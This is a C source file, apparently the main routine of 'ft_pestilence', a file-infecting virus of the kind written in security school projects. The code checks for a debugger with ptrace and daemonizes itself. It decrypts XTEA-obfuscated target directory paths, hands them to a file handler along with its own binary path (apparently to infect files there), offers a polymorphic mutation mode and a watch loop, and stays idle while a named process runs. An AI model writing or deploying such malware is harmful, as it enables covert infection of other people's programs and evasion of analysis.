#include <ft_pestilence.h>


int main(int argc, char **argv)
{
    if(check_ptrace())
        return 1;
    struct stat stats;
    uint32_t    path_test[4]    = {0x00f584ba, 0xe4d19214, 0xc7d14644, 0x827ce61f};
    uint32_t    path_test2[4]   = {0x00f584ba, 0xe4d19214, 0x86ca3393, 0x4fbab572};
    bool        is_rec          = false;
    bool        watch           = false;
    int         ret             = 0;

    daemonize();

    if(argc > 1 && !ft_strcmp(argv[1], "-r"))
        is_rec = true;
    if(argc > 1 && !ft_strcmp(argv[1], "-w"))
        watch = true;
    if(argc > 1 && !ft_strcmp(argv[1], "-p"))
    {
        polymorphy(argv[0]);
        return 0;
    }
    do
    {
        if(!check_process_by_name("firefox-esr"))
        {
            char *str_path = decrypt_xtea(sizeof(path_test) / sizeof(uint32_t), path_test);
            if(str_path && stat(str_path, &stats) == 0 && S_ISDIR(stats.st_mode))
                ret = file_handler(str_path, is_rec, argv[0]);
            if(str_path)
            {
                memset(str_path, 0, strlen(str_path));
                free(str_path);
            }
            str_path = decrypt_xtea(4, path_test2);
            if(str_path && stat(str_path, &stats) == 0 && S_ISDIR(stats.st_mode))
                ret = file_handler(str_path, is_rec, argv[0]);
            if(str_path)
            {
                memset(str_path, 0, strlen(str_path));
                free(str_path);
            }
        }
        sleep(5);
    } while(watch);
    return ret;
}